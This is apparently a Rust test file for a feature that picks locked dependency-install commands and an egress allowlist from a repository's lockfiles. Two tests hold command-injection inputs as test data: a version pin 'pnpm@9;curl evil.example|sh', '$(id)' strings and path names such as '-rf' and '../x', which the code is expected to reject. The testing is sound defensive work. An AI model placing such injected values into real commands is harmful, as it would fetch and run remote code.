//! Contract: `testing/feat-auto-repo-install.md`.

use std::collections::BTreeMap;

use super::*;
use crate::factory::egress::{EgressMode, EgressPolicy};

struct Fake(BTreeMap<&'static str, String>);

impl Files for Fake {
    fn paths(&self) -> Vec<String> {
        self.0.keys().map(|path| path.to_string()).collect()
    }

    fn read(&self, path: &str) -> Option<String> {
        self.0.get(path).cloned()
    }
}

fn of(files: &[(&'static str, &str)]) -> AutoSandboxSetup {
    let setup = propose(&Fake(files.iter().map(|(path, text)| (*path, text.to_string())).collect()));
    if !setup.sites.is_empty() {
        assert_eq!(EgressPolicy::parse(&setup.sites, &[]).unwrap().mode(), EgressMode::Allowlist);
    }
    setup
}

fn assert_proposes(files: &[(&'static str, &str)], install: &[&str], sites: &[&str]) {
    let setup = of(files);
    assert_eq!(setup.install, install, "{files:?}");
    let mut sites = sites.to_vec();
    sites.sort_unstable();
    assert_eq!(setup.sites, sites, "{files:?}");
}

#[test]
fn each_package_manager_gets_its_locked_install() {
    let npm = "registry.npmjs.org";
    assert_proposes(&[("package-lock.json", "{}")], &["npm ci"], &[npm]);
    assert_proposes(&[("npm-shrinkwrap.json", "{}")], &["npm ci"], &[npm]);
    assert_proposes(&[("bun.lock", "{}")], &["npm install -g bun@1", "bun install --frozen-lockfile"], &[npm]);
    assert_proposes(&[("bun.lockb", "")], &["npm install -g bun@1", "bun install --frozen-lockfile"], &[npm]);
    for (format, version) in [("5.4", "7"), ("'6.0'", "8"), ("'9.0'", "9")] {
        let tool = format!("npm install -g pnpm@{version}");
        assert_proposes(&[("pnpm-lock.yaml", &format!("lockfileVersion: {format}\n"))], &[&tool, "pnpm install --frozen-lockfile"], &[npm]);
    }
    assert_proposes(&[("yarn.lock", "# yarn lockfile v1\n")], &["yarn install --frozen-lockfile"], &["registry.yarnpkg.com", npm]);
    assert_proposes(
        &[("yarn.lock", "__metadata:\n  version: 8\n")],
        &["corepack enable", "COREPACK_ENABLE_DOWNLOAD_PROMPT=0 yarn install --immutable"],
        &["registry.yarnpkg.com", npm, "repo.yarnpkg.com"],
    );
    let python = ["github.com", "release-assets.githubusercontent.com", "pypi.org", "files.pythonhosted.org"];
    assert_proposes(&[("uv.lock", ""), ("requirements.txt", "")], &[GET_UV, "uv sync --frozen"], &python);
    assert_proposes(&[("requirements.txt", "six\n")], &[GET_UV, "uv venv --allow-existing && uv pip install -r requirements.txt"], &python);
    assert_proposes(&[("Cargo.lock", "")], &[GET_RUST, "cargo fetch --locked"], &["sh.rustup.rs", "static.rust-lang.org", "index.crates.io", "static.crates.io"]);
    assert_proposes(&[("go.mod", "")], &[GET_GO, "GODEBUG=netedns0=0 go mod download"], &["go.dev", "dl.google.com", "proxy.golang.org", "sum.golang.org"]);
}

#[test]
fn no_lockfile_gives_no_guess() {
    assert_proposes(&[("package.json", "{}"), ("poetry.lock", ""), ("Gemfile.lock", ""), ("README.md", "npm install")], &[], &[]);
}

#[test]
fn a_pinned_version_is_used_only_when_it_is_plain() {
    let with = |pin: &str| of(&[("pnpm-lock.yaml", "lockfileVersion: '9.0'"), ("package.json", &format!(r#"{{"packageManager":"{pin}"}}"#))]).install[0].clone();
    assert_eq!(with("pnpm@10.4.1+sha512.abc"), "npm install -g pnpm@10.4.1");
    assert_eq!(with("pnpm@10.0.0-rc.1"), "npm install -g pnpm@10.0.0-rc.1");
    for hostile in ["pnpm@9;curl evil.example|sh", "pnpm@$(id)", "pnpm@evil", "pnpm@9 evil", "bun@1.3.0", "pnpm", ""] {
        assert_eq!(with(hostile), "npm install -g pnpm@9", "{hostile}");
    }
}

#[test]
fn subfolders_install_in_place_and_a_tool_comes_once() {
    assert_proposes(
        &[("bun.lock", ""), ("sidecar/a/package-lock.json", "{}"), ("src-tauri/Cargo.lock", ""), ("tools/x/Cargo.lock", "")],
        &[
            "npm install -g bun@1",
            GET_RUST,
            "bun install --frozen-lockfile",
            "cd src-tauri && cargo fetch --locked",
            "cd sidecar/a && npm ci",
            "cd tools/x && cargo fetch --locked",
        ],
        &["registry.npmjs.org", "sh.rustup.rs", "static.rust-lang.org", "index.crates.io", "static.crates.io"],
    );
}

#[test]
fn other_peoples_and_test_lockfiles_are_left_out() {
    let left_out = ["node_modules/a/yarn.lock", "vendor/b/go.mod", "tests/app/package-lock.json", "examples/next/package-lock.json", ".github/x/package-lock.json", "a/b/c/d/package-lock.json"];
    assert_eq!(of(&left_out.map(|path| (path, ""))), AutoSandboxSetup::default());
    let hostile = ["a b/package-lock.json", "$(id)/package-lock.json", "a;id/package-lock.json", "-rf/package-lock.json", "../x/package-lock.json", "a\nid/package-lock.json"];
    assert_eq!(of(&hostile.map(|path| (path, ""))), AutoSandboxSetup::default());
    let many: Vec<String> = (0..30).map(|n| format!("p{n:02}/package-lock.json")).collect();
    let many: Vec<(&'static str, &str)> = many.into_iter().map(|path| (&*path.leak(), "")).collect();
    assert_eq!(of(&many).install.len(), MAX_FOLDERS);
}

#[test]
fn github_is_open_only_for_a_lockfile_that_downloads_from_it() {
    let opens = |name: &'static str, text: &str| of(&[(name, text)]).sites.contains(&"codeload.github.com".to_string());
    assert!(opens("Cargo.lock", r#"source = "git+https://github.com/a/b?rev=1#1""#));
    assert!(opens("package-lock.json", r#"{"resolved":"git+ssh://git@github.com/a/b.git#1"}"#));
    assert!(opens("pnpm-lock.yaml", "tarball: https://codeload.github.com/a/b/tar.gz/1"));
    assert!(!opens("Cargo.lock", r#"source = "registry+https://github.com/rust-lang/crates.io-index""#));
    assert!(!opens("package-lock.json", r#"{"funding":{"url":"https://github.com/sponsors/a"}}"#));
}

/// One small repository per package manager, and the command that shows the
/// dependency is there.
const REPOSITORIES: &[(&str, &str)] = &[
    ("npm", "node -p \"require('ms')(60000)\""),
    ("pnpm", "node -p \"require('ms')(60000)\""),
    ("yarn1", "node -p \"require('ms')(60000)\""),
    ("yarn4", "yarn node -p \"require('ms')(60000)\""),
    ("bun", "bun -p \"require('ms')(60000)\""),
    ("uv", "uv run --offline python -c 'import six; print(\"1m\", six.__version__)'"),
    ("cargo", "cargo run --offline -q && echo 1m"),
    ("go", "go run . 2>&1 && echo 1m"),
];

fn fixture(name: &str) -> std::path::PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../testing/fixtures/repo-install").join(name)
}

/// Copies a fixture into a repository of its own and commits it.
fn commit_fixture(name: &str, into: &Path) -> String {
    std::fs::create_dir_all(into).unwrap();
    let git = |args: &[&str]| {
        let out = crate::git::git_command(into).args(["-c", "user.name=t", "-c", "user.email=t@example.com"]).args(args).output().unwrap();
        assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    };
    let copied = std::process::Command::new("cp").arg("-R").arg(fixture(name).join(".")).arg(into).status().unwrap();
    assert!(copied.success());
    std::fs::write(into.join(".gitignore"), "node_modules\n.pnp.*\n.yarn\n.venv\ntarget\n").unwrap();
    git(&["init", "-q", "-b", "main"]);
    git(&["add", "-A"]);
    git(&["commit", "-qm", "seed"]);
    git(&["rev-parse", "HEAD"])
}

#[test]
fn real_lockfiles_are_read_from_the_commit_and_not_the_folder() {
    let dir = tempfile::tempdir().unwrap();
    for (name, _) in REPOSITORIES {
        let repo = dir.path().join(name);
        let commit = commit_fixture(name, &repo);
        let from = Commit { repo: &repo, commit: &commit };
        let setup = propose(&from);
        assert!(!setup.install.is_empty(), "{name}");
        assert!(!setup.sites.contains(&"codeload.github.com".into()), "{name}");
        std::fs::create_dir(repo.join("later")).unwrap();
        std::fs::write(repo.join("later/Cargo.lock"), "").unwrap();
        assert_eq!(propose(&from), setup, "{name}: an uncommitted lockfile counted");
    }
}

#[path = "repo_install_live_tests.rs"]
mod live;
